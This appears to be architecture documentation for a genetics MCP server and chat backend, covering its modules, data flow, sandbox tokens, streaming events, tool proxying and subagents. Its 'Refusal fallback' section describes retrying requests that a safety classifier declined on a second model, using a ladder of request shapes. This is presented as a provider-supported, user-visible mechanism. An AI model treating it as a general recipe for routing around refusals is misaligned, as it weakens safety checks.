- **Subagents do not receive them.** A subagent's system prompt is its skill instruction file
  (`subagent.py`), and its report is an intermediate artifact the main agent rewrites, not text
  the user reads. So "answer in Finnish" correctly produces English subagent reports and a Finnish
  final answer.
- **The standalone MCP server path does not apply them.** There is no server-side system prompt on
  that path at all — the client owns it — `_validate_user_token` (`mcp_server.py`) returns a
  bool and discards the identity behind the token, and the deployed `mcp-server` pod mounts no
  `chat-data` volume, so `llm_config.db` is not even reachable from it.
- **The OpenAI provider branch applies them too**, as one concatenated system message rather than
  two blocks: the split exists to give each half its own prompt-cache breakpoint, which that path
  has no equivalent for. Order matches Anthropic's — the envelope follows the server prompt. It
  previously dropped `user_instructions` outright with no log line, so a user with a set selected
  saw it applied in the UI while the model never received it; `provider` was client-selectable and
  `OPENAI_API_KEY` was wired into the pod, so that was reachable rather than theoretical
  (`genetics-results-suite-b3v`). `stream_chat` now rejects `provider="openai"` with a 400 before
  the stream opens (`genetics-results-suite-c4s` item 2). `OPENAI_API_KEY` is still wired into the
  pod and this branch is still present in `llm_service.py`, kept for a possible future
  reinstatement; what changed is that a request naming `openai` is now refused at the boundary
  before it can reach this code.

## Architecture

### Module structure

Every tracked file of the package, each module annotated with its docstring's summary, generated
by `scripts/gen-doc-blocks.py` from `git ls-files`. `schema_docs/` is generated in turn by
genetics-results-suite's `scripts/gen-sandbox-docs.py`.

<!-- BEGIN GENERATED: module-tree -->

```
src/genetics_mcp_server/
├── __init__.py                     # Genetics MCP Server - MCP tools and LLM service for genetics data.
├── access_check.py                 # Ask chat-backend whether an address holds a runtime access grant.
├── access_grants.py                # Runtime access grants: admit an address for a bounded time without a deploy.
├── broker_provisioning.py          # On-demand user provisioning for partner apps whose users reach /mcp through the RFC 7523 jwt-bearer grant (routers/broker_provisioning.py exposes it).
├── chat_api.py                     # FastAPI chat router for LLM-powered conversations about genetics data.
├── cost.py                         # Estimate API call cost from Anthropic token usage.
├── download_store.py               # Disk-persisted download storage for tool result TSV files.
├── llm_service.py                  # LLM service for handling chat interactions with multiple providers.
├── logging_config.py               # Structured JSON logging for GCP Cloud Logging.
├── mcp_client.py                   # Simple MCP client for calling tools on a running MCP server.
├── mcp_proxy.py                    # MCP proxy for integrating remote MCP servers.
├── mcp_server.py                   # Standalone MCP server for genetics data tools.
├── memory_digest.py                # Entity extraction and cross-session digest rendering for chat memory.
├── memory_gate.py                  # The single place that decides whether a caller gets cross-session chat memory.
├── prompt_cache.py                 # Keep Anthropic prompt-cache entries alive between real requests.
├── rate_limit.py                   # Per-user rate limiting for chat API requests.
├── sandbox_client.py               # HTTP transport between chat-backend and the sandbox supervisor.
├── sandbox_token.py                # Mint the per-execution, audience-scoped tokens the sandbox uses to reach db-api and results-api.
├── subagent.py                     # Subagent service for running parallel specialized agents.
├── turns.py                        # Server-owned chat turns.
├── url_fetch_client.py             # HTTP transport between chat-backend and the url-fetcher, and the per-user fetch cache.
├── auth/
│   ├── __init__.py                 # Authentication module for genetics MCP server.
│   ├── core.py                     # Authentication via X-Goog-Authenticated-User-Email header (set by IAP or oauth2-proxy).
│   └── dependencies.py             # FastAPI dependencies for authentication.
├── config/
│   ├── __init__.py                 # Configuration for genetics MCP server.
│   ├── defaults.py                 # Default LLM system prompt and configurations.
│   ├── prompt_blocks.py            # The system-prompt block type, shared by every prompt variant.
│   ├── prompt_condensed.py         # The condensed system prompt — `PROMPT_VARIANTS["condensed"]`.
│   └── settings.py                 # Configuration settings for genetics MCP server.
├── db/
│   ├── __init__.py                 # Database utilities for chat history and LLM config.
│   ├── chat_history_db.py          # SQLite service for chat history persistence.
│   ├── llm_config_db.py            # SQLite service for LLM configuration with change history.
│   └── singleton.py                # Singleton metaclass and per-thread connection base for the SQLite databases.
├── routers/
│   ├── __init__.py                 # API routers for chat history and LLM configuration.
│   ├── access_grants.py            # Admin endpoints for runtime access grants, plus the internal check other services call.
│   ├── admin.py                    # Admin router for viewing all conversations and usage analytics.
│   ├── api_tokens.py               # API token router for managing per-user MCP server access tokens.
│   ├── broker_provisioning.py      # POST /provision/{alias}: a partner app provisions one of its users for the jwt-bearer grant.
│   ├── chat_history.py             # Chat history router for managing persistent chat sessions.
│   ├── llm_config.py               # LLM Configuration router for managing editable system prompts and tool descriptions.
│   └── wrapped.py                  # The per-user "GeneGenie Wrapped" year-in-review shown on the chat front page.
├── schema_docs/
│   ├── __init__.py                 # The BigQuery view documentation, inlined into the system prompt.
│   ├── *.md
│   └── _availability.json
├── scripts/
│   ├── __init__.py
│   ├── analysis_timeseries.py      # Single source of truth for conversation-quality time-series aggregations.
│   ├── analyze_conversations.py    # Analyze conversation history to gain insights for improving the genetics AI assistant.
│   ├── analyze_variants.py         # Standalone CLI for variant list analysis.
│   ├── backfill_metrics_dates.py   # One-off hotfix: backfill the `created_at` field into an existing metrics.json.
│   ├── backfill_turn_metrics.py    # Backfill chat_turn_metrics from the chat-backend log sink, for turns that ran before the table existed.
│   ├── benchmark_counters.py       # Per-arm mechanics of a benchmark run: what the model DID, not how good the answer was.
│   ├── benchmark_scorecard.py      # Per-question scorecard for a saved replay_benchmark report.
│   ├── conversation_prompts.py     # Prompt templates for LLM-based conversation categorization.
│   ├── literature_judge.py         # Literature-evidence judge: how critically does a chat turn appraise the papers it cites?
│   ├── mcp_oauth_login.py          # Log a service identity in to an OAuth-protected MCP server and print its credentials.
│   ├── memory_premise_stats.py     # Premise measurement for cross-session memory: is there anything to remember?
│   ├── pairwise_judge.py           # Blind, order-randomised pairwise LLM judging of the replay benchmark's matched pairs.
│   ├── plot_conversation_scores.py # Plot evaluated conversation quality over time from analyze_conversations output.
│   ├── replay_benchmark.py         # Paired A/B replay benchmark for /chat/v1/chat.
│   └── wrapped.py                  # Store, list or remove a user's "GeneGenie Wrapped" year-in-review.
├── sdk/
│   ├── __init__.py                 # The `genetics` SDK — importable data access for scripts.
│   ├── _mr_estimators.py           # Two-sample MR estimators over a harmonised instrument frame.
│   ├── _runner.py                  # Runs the SDK's async client from synchronous script code.
│   ├── _structure_contract.py      # The slice of the protein structure release contract that `genetics.structure` computes with.
│   ├── client.py                   # Async client behind the `genetics` SDK.
│   ├── enrichment.py               # Gene set enrichment: which gene sets a list of genes, or a gene-level statistic, points at.
│   ├── errors.py                   # Errors raised by the genetics SDK.
│   ├── linemodels.py               # Line models: cluster effect estimates by the linear relationship between them.
│   ├── mr.py                       # Mendelian randomization: instruments, harmonisation, estimates and checks in one call.
│   ├── plots.py                    # Standard plots, drawn the same way every time.
│   └── structure.py                # Protein structure geometry: Cα distances, PAE and 3D neighbourhoods on predicted models.
├── skills/
│   ├── __init__.py                 # Skill definitions and sandbox tools for subagents.
│   ├── definitions.py              # Skill definitions for subagents.
│   ├── sandbox_tools.py            # Sandbox tools for subagent file access.
│   └── instructions/
│       └── *.md
└── tools/
    ├── __init__.py                 # MCP tools for genetics data access.
    ├── alphagenome.py              # Client for the AlphaGenome Atlas API (regulatory-track variant effect prediction).
    ├── alphagenome_comparison.py   # Measured suite data placed beside AlphaGenome's prediction for the same variant.
    ├── chembl.py                   # Client for the ChEMBL REST API (drug mechanisms, indications, bioactivity).
    ├── definitions.py              # Tool definitions for genetics data access.
    ├── executor.py                 # Tool executor - handles HTTP calls to genetics API and external services.
    ├── orchestration.py            # The half of the tool executor that orchestrates other services.
    ├── sql_safety.py               # Validation of caller-supplied values that get spliced into server-built BigQuery SQL.
    └── uniprot.py                  # Client for the UniProt REST API and the EBI Proteins API.
```

<!-- END GENERATED: module-tree -->

### Data flow

1. **MCP Server mode**: Client → FastMCP → ToolExecutor → Genetics API
2. **Chat API mode**: HTTP → FastAPI → LLMService → Anthropic → ToolExecutor → Genetics API (the `_stream_openai` branch is still in the code but refused at the request boundary since `genetics-results-suite-c4s`)
3. **Subagent mode**: Main Agent → `launch_subagents` tool → SubagentService → parallel Claude API calls → ToolExecutor/External Tools → results aggregated back to main agent
4. **SDK mode**: script → `genetics_mcp_server.sdk` → GeneticsClient → ToolExecutor → Genetics API / BigQuery. Same executor, different entry point: no tool schema, no context row cap, polars frames instead of result envelopes.

### Sandbox transport (`sandbox_client.py`)

The client half of the seam between chat-backend and the code-execution sandbox. The wire
contract lives in `docs/code-execution-security.md` §2 of **genetics-results-suite**, not
here, and that is structural rather than an oversight: the sandbox image pip-installs only
the SDK's import closure and prunes the rest, so the supervisor and this client cannot share
a module and the document is the only definition both ends can read. Every number the two
sides must agree on is a named constant at the top of `sandbox_client.py` rather than a
literal at a call site.

- **One credential per execution, minted at the last possible moment.** `execute()` calls
  `mint_execution_tokens` *inside* the retry loop. The tokens live 300s and a queued
  execution eats that slack (a full queued wait then a full run leaves ~60s of token life),
  so a pair minted before a wait would spend itself on the wait.
- **Fail closed.** `SandboxTokenUnavailable` is never caught. With no signing key there is no
  execution — the alternatives are sending no credential or sending `INTERNAL_API_SECRET`,
  which are the two outcomes the mechanism exists to prevent. Tokens are never logged, and a
  token echoed back by the supervisor in **either** half of an error object — `error.type` as
  well as `error.message` — is scrubbed and capped before any error text is built or attached
  to the exception (`error.type` is carried onto `SandboxError.error_type`, so scrubbing only
  the formatted message would have left the raw value on the exception).
- **A retry always mints a fresh `execution_id`.** A repeated id is refused with
  `409 DuplicateExecutionId`, so reusing one after a `429` would turn a queue collision into
  a hard failure. `409 TokenExpired` is the opposite case and is retried immediately.
- **"No sandbox" is a distinct failure from "your script failed".** `SandboxUnavailable`
  covers a refused connection, `503 NotReady` and gateway errors, because `strategy: Recreate`
  plus a 130s termination grace leaves no sandbox at all for up to ~130s of a deploy. The read
  deadline is queue wait **plus** the full run plus margin, so it clears the supervisor's own
  worst case; a script that runs too long is a `200` with `status: "timeout"`, never an
  exception here.
- **Transport only.** The supervisor's result object is returned unchanged for the tool layer
  to render. `error.type` is treated as an open string — the reserved supervisor names are
  branched on, anything else is carried through as an opaque label.
- **No total deadline, deliberately.** Each attempt is bounded; the sum is not (~585 s worst
  case). The cap belongs to whoever owns the chat turn, and that is `run_analysis` — see
  `ServerToolExecutor._RUN_ANALYSIS_DEADLINE_S` under Code execution tools. Its only caller is that
  handler.

### Turn termination and truncation

`_stream_anthropic()` decides whether to keep looping from three signals, not one:

- **`tool_use` blocks present, turn not truncated** — execute the tools and continue the
  loop, as before.
- **`stop_reason == "max_tokens"`** — the turn was cut off by the output cap. The partial
  assistant turn is fed back followed by a user turn asking it to resume (a *trailing
  assistant* message would be a prefill, which Opus 4.6+ rejects), up to
  `MAX_CONTINUATIONS` times. Only if it is still truncated after that does the stream
  append a visible "cut short by the output token limit" notice.

  The cut lands in one of two places and the branch handles both. After the text, the turn
  carries no `tool_use` block and `CONTINUE_TRUNCATED_PROMPT` asks the model to continue
  where it stopped. Inside a tool call's streamed arguments, it carries a `tool_use` whose
  input never finished arriving — commonly `{}` — and that call is **dropped rather than
  dispatched**: it leaves the replay too, since a `tool_use` with no matching `tool_result`
  is rejected. `CONTINUE_TRUNCATED_TOOL_CALL_PROMPT` then tells the model its arguments were
  truncated, that nothing ran, and to reissue the work as several smaller calls. Naming the
  cause is load-bearing. Dispatching the partial call instead raises `missing 1 required
  positional argument`, which reads as a server fault, so the model reissues the same
  oversized call and every iteration burns the full output cap.
- **`stop_reason == "end_turn"`, no tool_use blocks, no tool ran all turn, and the text
  presents unfilled results** — the model announced a query it never made and tabled up
  placeholders in place of the answer. Resumed the same way with
  `CONTINUE_UNFILLED_PROMPT`, sharing the `MAX_CONTINUATIONS` budget; if it keeps coming
  back unfilled, a "results above were left unfilled" notice is appended.
- **`stop_reason == "refusal"`** — a safety classifier declined the request (Fable's cover
  research biology, so a genetics question can trip one) and no fallback answered, neither
  the server-side one nor the client-side credit retry below. The turn ends there: no tool
  in it is executed, it is not resumed, and a "model declined this request" notice carrying
  the category and explanation is appended to whatever partial text streamed before the
  classifier fired. `stop_details` is read off the raw `message_delta` event in
  `_stream_with_retries`, not off the final message: the pinned SDK's stream accumulator
  copies `stop_reason` from that delta and drops `stop_details`, so the final message
  carries `None` whatever the API said, and a refusal can also arrive with a `null`
  category by design.

### Refusal fallback

Every request to a model that runs refusal classifiers carries Anthropic's server-side
`fallbacks` parameter (`REFUSAL_FALLBACK`, default `"default"`: Anthropic picks the
substitute by refusal category; a model id pins it; empty turns it off). The pinned SDK
does not type the parameter, so `_refusal_fallback_params()` sends it in `extra_body`
with the matching beta header. When the fallback fires the API answers in the same
stream and the response carries:

- a `fallback` content block at the switch point, naming the model that declined and the
  one that continued. The stream turns it into a visible "*[Claude Fable 5.1 declined this
  request; Claude Opus 5 answered instead]*" line at that position, persists the same line
  as a text block, and never replays the marker. Blocks before the marker were written by
  the declining model: its thinking and any tool calls there are dropped from what is
  executed, persisted and replayed (`_replayable_content`), since the API rejects them
  echoed back and the calls never ran.
- `model` naming the model that produced the message. Cost and the context-window meter
  use that model, not the requested one. A conversation that fell back once is routed
  straight to the fallback model for about an hour with no marker block; the loop detects
  that from `model` alone and appends "*[Answered by Claude Opus 5]*" after the text.

The server-side fallback leaves two refusals standing: a category with no recommended
fallback (including the `null` category), and a streaming decline that fires while a
tool-use block is still open on the stream — the shape a tool-heavy turn refuses in, and
the one every standing refusal in prod up to 2026-09-22 had. Those are retried client side
on `REFUSAL_RETRY_MODEL` (default `claude-opus-5`, one of Fable's permitted credit targets;
empty turns it off). The request also carries the `fallback-credit-2026-07-01` beta, so the
refusal's `stop_details` brings a one-time credit token; redeemed on the retry it reprices
the new model's prompt-cache write as a read. The retry is the refused body with only
`model` changed, `fallbacks` and its header removed and the token added, in the shapes the
API accepts, richest first (`_refusal_retry_ladder`): continuing the partial output by
appending the refused turn as an assistant message (its text and thinking, never its tool
calls, which did not run) unless `fallback_has_prefill_claim` is false; then the unchanged
body with the token; then without the token, forfeiting the credit. A 400 on a rung falls
to the next; "redemption temporarily unavailable" ends the ladder and the refusal stands;
any other error propagates. Each rejection arrives before anything streams, so the
"*[Claude Fable 5.1 declined this request; Claude Opus 5 answered instead]*" notice is
emitted only once a retry is answering, and the refused attempt is billed like any other
call (a mid-stream refusal charges the output already streamed). The rest of the turn then
stays on the retry model, with neither the server-side fallback nor the spent credit, and
the assistant turn is persisted and replayed as the declined model's text, the notice, and
the retry model's blocks in that order. A retry model that refuses too reaches the user as
the notice above, naming its category.

`_has_unfilled_output()` decides the third case from the artifact — placeholder cells such
as `*[from query]*`, or a column-label header with no data under it — never from "let me
pull the rows" phrasing. Over the stored chat history the phrasing fires on five times as
many turns, mostly ones that correctly stop to wait for the user ("paste your gene list and
I'll run it"), where resuming would answer on the user's behalf. Markdown links count as
data (citation tables are full of them), and a two-column header-only table is left alone
because that is also how a single labelled value is written (`| Result | 0 rows |`). The
system prompt carries the matching rule against presenting output that was never retrieved;
the loop guard is the backstop for when the model writes one anyway.

This matters because `max_tokens` bounds thinking *and* visible text together, so a
reasoning-heavy turn can exhaust the budget mid-sentence. Ignoring `stop_reason` made that
indistinguishable from a completed answer: the loop broke, `done` was emitted, and the
client persisted a truncated response with no error and no marker.

Both loops send the same continuation instruction for the `max_tokens` case,
`CONTINUE_TRUNCATED_PROMPT` in `config/defaults.py`. The unfilled-results guard is chat-only:
a subagent's report goes back to the main agent, which can challenge it, rather than to a
user reading a table.

`thinking` is set explicitly to `{"type": "adaptive", "display": "summarized"}` for models
that support it (`model_supports_adaptive_thinking()` in `settings.py`; the 4.6 generation
and later) rather than relying on per-model defaults — Opus 5 thinks when the parameter is
unset while 4.8/4.7 do not, so leaving it off makes the token budget depend on which model
happens to be configured. Thinking blocks are streamed as keepalives but deliberately not
persisted in `message_content`: they are only replayable to the model that produced them.

Short structured calls go the other way and turn thinking **off**: session-title
generation (`routers/chat_history.py`) and every `analyze_conversations.py` call
produce a title or a JSON object, so reasoning would only eat the token budget — a
50-token title has no room for it. `model_rejects_disabled_thinking()` guards the
opt-out, since Fable and Mythos always think and 400 on `{"type": "disabled"}`.
Responses on those paths are read by concatenating `text` blocks, never
`content[0]`, which on a thinking-capable model is a `ThinkingBlock` with no
`.text` — that mismatch is what broke the nightly analysis job on Opus 5.

### SSE event types

The chat API streams responses as Server-Sent Events (SSE). Each event is a JSON object with a `type` field:

| Event type | Description | Key payload fields |
|------------|-------------|--------------------|
| `content` | Streamed text token from the LLM response | `content` (string) |
| `thinking` | Keepalive emitted while the model reasons. Carries no reasoning content — thinking deltas do not reach the text stream, so without this tick a long reasoning phase reads as a stalled connection to the client's inactivity timeout. Rate-limited to one per 10s. The reasoning text itself travels only as `thinking_summary`, and only on request | none |
| `thinking_summary` | The iteration's **summarized** reasoning, emitted only when the request set `capture_thinking`. The browser never sets it, so this event does not exist on the UI path; the replay benchmark does, so a transcript can show the reasoning behind each tool call. Never the raw chain of thought — no model exposes it — and never persisted: the text is deliberately kept out of `message_content` even while it is being streamed, so a caller that asks for it cannot write reasoning into a stored conversation or replay it to the model. `redacted_thinking` blocks emit nothing, their payload being encrypted | `iteration`, `text` |
| `usage` | Context usage and timing snapshot after each agentic loop iteration | `iteration`, `input_tokens`, `cache_read`, `cache_create`, `output_tokens`, `total_input_tokens`, `total_output_tokens`, `context_window`, `context_percent`, `turn_elapsed_ms`, `model_ms`, `model_attempts` |
| `tool_use` | One per tool call, emitted before the tool runs. Carries the input **whole** — the client renders it as a collapsed disclosure, so nothing is sized for reading inline. `input` has had `user`/`session_id` dropped for `run_analysis` and `backend` resolved for `search_scientific_literature` | `id` (the `tool_use` block id, what `script_result` correlates against), `name`, `input` (object) |
| `script_result` | Outcome of one completed `run_analysis`, emitted before the next iteration's `usage` | `iteration`, `tool_use_id`, `ran`, `ok`, `status`, `timed_out`, `exception`, `limit`, `duration_ms` |
| `image` | Base64-encoded image (e.g., PheWAS plot) | `image_data` (base64 string), `image_format`, `image_alt` |
| `error` | Error message from the backend | `content` (error string) |
| `done` | Signals the stream is complete | `message_content` (assistant text + `tool_use` blocks for persistence), `tool_results` (the `tool_result` blocks for this turn, for persistence) |

The `usage` event is emitted by `_stream_anthropic()` in `llm_service.py` after token accounting in each iteration of the agentic loop. It is yielded as a `StreamChunk(type="usage")` with a JSON-serialized payload. The `event_generator()` in `chat_api.py` forwards it as an SSE event, spreading the usage fields into the top-level payload alongside `"type": "usage"`.

Payload fields for `usage`. Every token count is for the **current** API call unless its
name says `total_`:
- `iteration` — current agentic loop iteration number
- `input_tokens` — the **whole context** sent in this call, i.e. Anthropic's
  `input_tokens + cache_read_input_tokens + cache_creation_input_tokens`. It is **not**
  the billed uncached input, and it is not comparable to `total_input_tokens`, which
  accumulates only the uncached part. Named for what the frontend meter renders; its
  meaning is deliberately frozen (`genetics-results-suite-n3p`)
- `cache_read` — the part of `input_tokens` served from the prompt cache
- `cache_create` — the part of `input_tokens` written into the prompt cache. Kept apart
  from `cache_read` because a cache write is priced far above a cache read (see
  `_PRICING` in `cost.py`), so folding them together makes an exact cost underivable
- `output_tokens` — output tokens generated in this call
- `total_input_tokens` — cumulative **billed uncached** input across all iterations so
  far, i.e. the running sum of `input_tokens - cache_read - cache_create`
- `total_output_tokens` — cumulative output tokens across all iterations
- `context_window` — total context window size for the model (from `get_context_window()`)
- `context_percent` — percentage of the context window this call filled
  (`input_tokens / context_window * 100`)
- `turn_elapsed_ms` — milliseconds **since the turn started** (the same monotonic zero as
  the `wall_ms` written to `chat_turn_metrics`), sampled the moment this iteration's model
  response completed. Cumulative, not a per-iteration delta — the delta is the difference
  between consecutive values, so both readings are available and neither has to be guessed
- `model_ms` — wall time of **this iteration's model call**, which is *not* the same as
  model latency: the timed span encloses the whole transient-error retry loop, so a retry's
  1/2/4 s backoff sleep is inside the figure, and because the producer is an async generator
  yielding per delta it also carries downstream SSE serialisation and socket backpressure.
  `turn_elapsed_ms` minus the previous iteration's `turn_elapsed_ms` minus this `model_ms`
  is exactly the previous iteration's tool phase, because this chunk is emitted before any
  tool of its own iteration runs
- `model_attempts` — how many times the streaming call was attempted this iteration (`1`
  when it succeeded first time). Emitted so that a retry-inflated `model_ms` is
  *identifiable* rather than merely disclaimed; the backoff schedule is deterministic
  (1 + 2 + 4 s), so an attempt count bounds how much of the figure is sleep

Payload fields for `script_result`, one per completed `run_analysis` call:
- `iteration` — the agentic-loop iteration whose model response requested the script
- `ran` — whether the **sandbox executed** the script at all. That is the only question it
  answers. It is **not** a verdict on whose fault a non-run was: `false` covers a restarting
  sandbox, a full queue and an unminted signing key, which say nothing about the script —
  but it also covers `EmptyScript` (the model emitted blank or non-string `code`) and
  `SandboxRejected` (the model chose a `timeout_s` outside 1..120, or oversize code), which
  are the model's doing entirely. A consumer splitting model faults from infrastructure
  faults classifies on `status`, never on `ran` alone
- `ok` — whether the script succeeded. **There is no `exit_code`**: the supervisor answers
  with a status string, so an exit code would be invented rather than measured
- `status` — the supervisor's `ok` / `error` / `timeout` / `limit` when `ran`, otherwise
  the executor's error type (`EmptyScript`, `SandboxRejected`, `SandboxUnavailable`,
  `SandboxBusy`, `SandboxNotConfigured`, `TurnBudgetExceeded`, …). Every non-run shape sets
  one — the blank-script shape gained `EmptyScript` for exactly this reason, since without
  it the chunk read `unknown`, indistinguishable from a genuine transport fault
- `timed_out` — the **script's own** wall clock fired; not the turn budget, whose expiry
  leaves the script possibly still running
- `exception` — the script's exception type when it failed, else `null`
- `limit` — which sandbox limit fired (`OutputLimit`, `MemoryLimit`, …), else `null`
- `duration_ms` — the sandbox's own measured execution time when it reported one

The chunk carries metadata only: the script's source, its output and its artifact names
stay in the `tool_result` the model reads. It is what `replay_benchmark.py` counts script
failures and retry loops from.

A consumer can therefore price **the main agentic loop's Anthropic API calls** exactly
from the stream alone, with no `chat_turn_metrics` row: uncached input is
`input_tokens - cache_read - cache_create`, and the three components go to
`estimate_cost()` unchanged. This matters because secret chat — which every
replay-benchmark request uses — writes no metrics row at all.

That is not the same as pricing the whole turn. Four things sit outside the sum, and the
first two sit outside the `chat_turn_metrics` row as well, so the stream and the row
agree with each other while both understate what was billed:

- **Subagent calls.** `subagent.py` issues its own `messages.create` and keeps private
  token counters; `_stream_anthropic()` accumulates only `iter_cost` into `total_cost`.
  A turn that calls `launch_subagents` costs strictly more than either source reports.
- **Retried attempts.** A mid-stream overload/529 is retried in place, and only the
  succeeding attempt's `message.usage` is ever read. Tokens burned by the abandoned
  attempts are billed and invisible.
- **The OpenAI path emits no `usage` chunk at all.** `_stream_openai()` yields text and
  `done` only, so this whole section is Anthropic-path-only. `replay_benchmark.py`
  handles that case with a `no_usage_chunks` status rather than a zero. Since
  `genetics-results-suite-c4s` refuses `provider="openai"` with a 400 before the stream
  opens, no request reaches that path and the status now covers other causes.
- **The stream carries no model name.** `estimate_cost()` falls back to Sonnet pricing
  for anything unrecognised (`has_pricing()` exists so callers can refuse instead), so
  the consumer must learn the model out-of-band and pass it in.

The frontend uses `usage` events to render a live progress bar showing how much of the model's context window has been consumed during the conversation.

### Tool execution

Tools are defined once in `tools/definitions.py` with:
- Name and description
- Parameter schemas (type, required, defaults)
- Registration helpers for both FastMCP and Anthropic formats

`get_anthropic_tools` also forwards `minimum`/`maximum`/`pattern` into each parameter's `input_schema`, so a numeric bound is a declared schema constraint rather than prose in the description that the model is merely asked to respect. Which parameters declare one follows the enforcement behind them: a REJECTED bound (the `sql_int`/`sql_float` sites, and the sandbox `timeout_s`) mirrors code that raises, and is also declared on the MCP surface as a pydantic `Annotated[..., Field(ge=, le=)]`, where it actually rejects; a CLAMPED bound (the `max_results`/`size` parameters) mirrors code that silently coerces an out-of-range value into range, so it is advisory-only on the Anthropic surface and deliberately not declared on MCP — rejecting there would break a live client sending a value that works today. A clamped bound is only declared where the clamp applies to every value that reaches it: `search_uniprot.size` declares no `minimum` because `size or _DEFAULT_SEARCH_SIZE` short-circuits on `0` and returns the default (25), not the floor. The full set of declared bounds is enumerated in the suite's `docs/chat-tool-reference.md`.

The `ToolExecutor` class implements each tool as an async method that:
1. Builds the request to the genetics API
2. Handles errors and 404 responses gracefully
3. Optionally summarizes large result sets
4. Returns structured JSON with `success` flag

### External MCP proxying

The `mcp_proxy.py` module allows connecting to remote MCP servers:
1. Fetches tool definitions via JSON-RPC initialize, the `notifications/initialized` the spec has the client send next, then tools/list
2. Dynamically creates wrapper functions using exec()
3. Forwards tool calls to the remote server
4. Parses SSE responses, picking the JSON-RPC response by request id: a server may put notifications (C3PO logs one per knowledge-base query) on the stream ahead of it

Each `EXTERNAL_MCP_SERVERS` entry is `URL[|option]...`, parsed by `ServerConfig.parse`: an
option is `key=value` for `path` (the endpoint under the URL, default `/mcp`, `/` for a server
answering at its root), `timeout`, `token`, `oauth`, `tools` (a `+`-separated allow-list,
applied beside `EXTERNAL_MCP_EXCLUDE_TOOLS`) or `prefix` (registers `<prefix>_<name>`, so a
server's names cannot shadow a local tool's), and anything else is a static bearer token, which
keeps the original `URL|TOKEN` form parsing. `build_proxy_client` turns an entry into a client
and is the one constructor path for chat-backend, the RAG server and the standalone MCP server.

`oauth=<ENV>` is for a server behind OAuth 2.1 with no client-credentials grant (C3PO, DepMap). The env
var holds the JSON that `scripts/mcp_oauth_login.py` writes after an operator completes the
authorization-code flow once, pasting the redirect address back since the browser is not on
the machine running it (AuthKit refuses the device-code grant to a dynamically registered
client): `token_endpoint`, `client_id`, `refresh_token`. The helper locates the protected-resource
metadata through the `resource_metadata` hint in the endpoint's 401, then the root and the
path-suffixed RFC 9728 locations (C3PO serves the root form, DepMap only `/mcp`'s), and takes
`--scope` because DepMap refuses `offline_access` yet issues a refresh token without it.
`OAuthRefreshTokenSource`
mints access tokens from it on demand, refreshing inside a 60 s margin of expiry and after any
401/403 on a call, and writes the rotated refresh token to `EXTERNAL_MCP_STATE_DIR/<ENV>.json`,
reading it back ahead of the seed on the next start unless the seed itself changed. A token
refresh is a blocking round trip and runs off the event loop. An entry whose `oauth=` var is
unset is skipped with the reason logged rather than registered unauthenticated.

### Subagent system

The subagent system enables the main agent to launch parallel specialized agents for complex queries. When enabled, the main agent has access to a `launch_subagents` tool that dispatches tasks to specialized subagents.

**Skills** define subagent capabilities:
- `genetics_data_extraction` — API tools for GWAS, QTL, credible sets, etc.
- `literature_review` — scientific literature and web search
- `database_analysis` — complex SQL queries against the genetics database
- `variant_list_analysis` — analyze multiple variants for shared patterns
- `data_analysis` — writes a Python analysis script, runs it with `run_analysis`, and iterates on failures before reporting

Each skill has:
- A markdown instruction file (system prompt) in `skills/instructions/`
- An explicit set of tool names controlling which tools the subagent can use
- Configurable model, output-token cap (`max_tokens`) and max iterations; the timeout is the deployment-wide `SUBAGENT_TIMEOUT`, not per skill
- Optional file read, for skills that inspect uploaded files
- `include_external` flag — when `True`, external MCP server tools (e.g. gnomAD, Open Targets) are appended to the subagent's tool set via `get_external_anthropic_tools()`. Currently enabled for `genetics_data_extraction`.

**Recursive launch prevention**: Subagent tool sets explicitly exclude `launch_subagents` by name to prevent recursive launches; its `analysis` group plays no part in that.

**Identity**: `run_subagents(tasks, progress_callback, *, user, session_id, gateway_asserted)` takes the caller's authenticated identity from the request context and carries it to `_execute_subagent_tool`, which injects it into `run_analysis` after stripping any same-named key the model wrote. It is keyword-only so no positional call site can slide a task field into the subject of a per-execution credential. Both `run_subagents` call sites are in `llm_service` (the streaming path and `_execute_tool`) and both pass the same triple the main path's own `run_analysis` injection uses.

**Parallel executions do not run in parallel.** The sandbox is `replicas: 1` behind a one-running / two-waiting scheduler, so four `data_analysis` subagents means one runs, two queue and the fourth is rejected. What the fan-out buys is context isolation — each subagent's failed script attempts stay in its own context — not wall-clock.

**Figures a subagent produces are not displayed.** Image artifacts are streamed to the user from the main chat loop's own `run_analysis` results; a subagent's tool result is JSON going back to the subagent, so `_execute_subagent_tool` strips the base64 and leaves the artifact names for the report.

**Advertisement gated on availability**: `launch_subagents` is advertised to the LLM only when the subagent service actually initialized (`self.subagent_service is not None`), not merely when `ENABLE_SUBAGENTS` is set. The service requires a live Anthropic client + executor in addition to the flag, so `_stream_anthropic()` adds `launch_subagents` to the effective `disabled_tools` whenever the service is absent. This single source of truth prevents the LLM from seeing a tool that would return "subagent service isn't available" on call.

**Report truncation**: the subagent loop applies the same `stop_reason` handling as the main
chat loop (see "Turn termination and truncation"). A report stopped by the output cap is
resumed up to `MAX_CONTINUATIONS` times, with the carried-over text prepended so the report
reads as one piece. If it is still incomplete, `SubagentResult.truncated` is set, a
`[TRUNCATED: ...]` marker is appended to the output, and the flag is passed through
`run_subagents()` into the tool result — so the main agent knows it is reasoning over
partial findings instead of treating a fragment as the subagent's complete answer.
`skill.max_tokens` covers thinking as well as report text.

**Cost and token tracking**: `SubagentResult` accumulates `input_tokens` and `output_tokens` across all iterations of a subagent's agentic loop. After `launch_subagents` completes, `llm_service.py` sums tokens across all subagent results and logs an aggregated cost estimate using the same `estimate_cost()` function as the main agent.

**Subagent IDs**: Each subagent receives a unique ID (`sa-1`, `sa-2`, ...) assigned sequentially when `run_subagents()` launches them. The ID appears in all log messages and progress callbacks, e.g. `Subagent 'literature_review' [sa-2] calling search_scientific_literature(query='PCSK9')`.

**Progress streaming**: Subagent progress is streamed to the user in real time via an `asyncio.Queue` bridge:
1. `SubagentService.run_subagents()` accepts an optional `progress_callback` invoked at subagent start, each tool call, completion, and failure
2. Progress messages include the subagent ID and tool call parameters formatted by `_format_tool_params()` — a helper that produces compact `(key='value', ...)` strings, truncating long values and representing complex types as `<list>`/`<dict>`
3. In `llm_service.py`, the callback puts messages onto an `asyncio.Queue`
4. The main streaming loop drains the queue, yielding each message as an SSE `StreamChunk` (displayed as italicized status text)
5. A sentinel `None` signals all subagents have finished, ending the drain loop
6. Regular tools and subagents run concurrently — regular tool tasks are gathered alongside the subagent task

